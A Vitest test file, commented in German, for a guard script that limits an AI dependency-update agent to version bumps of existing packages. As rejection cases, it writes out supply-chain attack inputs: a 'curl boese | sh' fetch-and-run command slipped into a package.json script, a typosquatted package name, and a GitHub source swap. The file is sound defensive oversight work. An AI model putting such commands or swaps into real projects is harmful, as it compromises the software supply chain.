import { describe, expect, it } from 'vitest'
import { checkChanges, checkPackageJson, checkWorkspaceYaml } from '../../../scripts/deps-agent-scope.mjs'

/**
 * Der Zaun des Abhängigkeits-Agenten (`.github/workflows/ai-maintenance.yml`):
 * nur Versionen vorhandener Abhängigkeiten dürfen sich ändern. Ein Zaun, der
 * nie rot wird, ist keiner — je Regel steht hier ein Gegenbeispiel.
 */
const YAML = [
  'packages:',
  '  - \'packages/*\'',
  'overrides:',
  '  h3: ^1.15.11',
  'catalog:',
  '  # In-Memory-Zip, heute 0.8.3',
  '  fflate: ^0.8.3',
  '  \'@nuxt/ui\': ^4.12.0',
  '',
].join('\n')

const PKG = JSON.stringify({
  name: '@pukalani/brand',
  scripts: { test: 'vitest run' },
  dependencies: { 'fflate': 'catalog:', 'zod': '^4.1.0', '@pukalani/core': 'workspace:*' },
}, null, 2)

describe('checkWorkspaceYaml', () => {
  it('nimmt einen Versions-Wechsel im Katalog samt Kommentar', () => {
    const next = YAML.replace('fflate: ^0.8.3', 'fflate: ^0.8.4').replace('heute 0.8.3', 'heute 0.8.4')
    expect(checkWorkspaceYaml(YAML, next)).toEqual({ findings: [], names: ['fflate'], overrides: false })
  })

  it('meldet einen overrides-Eintrag (wirkt quer durch den Baum)', () => {
    const result = checkWorkspaceYaml(YAML, YAML.replace('h3: ^1.15.11', 'h3: ^1.15.12'))
    expect(result.findings).toEqual([])
    expect(result.overrides).toBe(true)
  })

  it('lehnt ein neues Paket ab (Zeilenzahl)', () => {
    const next = YAML.replace('  fflate: ^0.8.3', '  fflate: ^0.8.3\n  evil: ^1.0.0')
    expect(checkWorkspaceYaml(YAML, next).findings[0]).toMatch(/Zeilenzahl/)
  })

  it('lehnt eine Quelle statt einer Version ab', () => {
    const next = YAML.replace('fflate: ^0.8.3', 'fflate: github:boese/fflate')
    expect(checkWorkspaceYaml(YAML, next).findings[0]).toMatch(/semver/)
  })

  it('lehnt einen Namenstausch ab', () => {
    const next = YAML.replace('fflate: ^0.8.3', 'fflat3: ^0.8.3')
    expect(checkWorkspaceYaml(YAML, next).findings[0]).toMatch(/Name/)
  })

  it('lehnt Änderungen außerhalb von catalog/overrides ab', () => {
    const next = YAML.replace('- \'packages/*\'', '- \'packages/**\'')
    expect(checkWorkspaceYaml(YAML, next).findings).toHaveLength(1)
  })
})

describe('checkPackageJson', () => {
  it('nimmt einen Wechsel von semver zu semver', () => {
    const next = PKG.replace('"^4.1.0"', '"^4.2.0"')
    expect(checkPackageJson('packages/brand/package.json', PKG, next)).toEqual({ findings: [], names: ['zod'] })
  })

  it('lehnt ein neues Paket ab', () => {
    const next = PKG.replace('"zod": "^4.1.0"', '"zod": "^4.1.0", "evil": "^1.0.0"')
    expect(checkPackageJson('p', PKG, next).findings[0]).toMatch(/hinzugefügt/)
  })

  it('lehnt den Wechsel von catalog: zu einer Version ab', () => {
    const next = PKG.replace('"fflate": "catalog:"', '"fflate": "^0.8.4"')
    expect(checkPackageJson('p', PKG, next).findings[0]).toMatch(/semver/)
  })

  it('lehnt eine geänderte Skript-Zeile ab', () => {
    const next = PKG.replace('vitest run', 'curl boese | sh')
    expect(checkPackageJson('p', PKG, next).findings[0]).toMatch(/außerhalb/)
  })
})

describe('checkChanges', () => {
  it('lehnt jede andere Datei ab', () => {
    const result = checkChanges([{ status: 'M', path: '.github/workflows/deploy.yml', oldText: 'a', newText: 'b' }])
    expect(result.findings.join('\n')).toMatch(/außerhalb des Zauns/)
  })

  it('lehnt neue Dateien ab', () => {
    expect(checkChanges([{ status: 'A', path: 'packages/x/package.json' }]).findings[0]).toMatch(/nur geänderte/)
  })

  it('lässt den Lockfile nur mit Erlaubnis durch', () => {
    const yaml = { status: 'M', path: 'pnpm-workspace.yaml', oldText: YAML, newText: YAML.replace('^0.8.3', '^0.8.4') }
    const lock = { status: 'M', path: 'pnpm-lock.yaml' }
    expect(checkChanges([yaml, lock]).findings).toHaveLength(1)
    expect(checkChanges([yaml, lock], { allowLockfile: true })).toEqual({ findings: [], names: ['fflate'], overrides: false })
  })

  it('lehnt eine leere Änderung ab', () => {
    expect(checkChanges([]).findings[0]).toMatch(/keine Änderung/)
  })
})
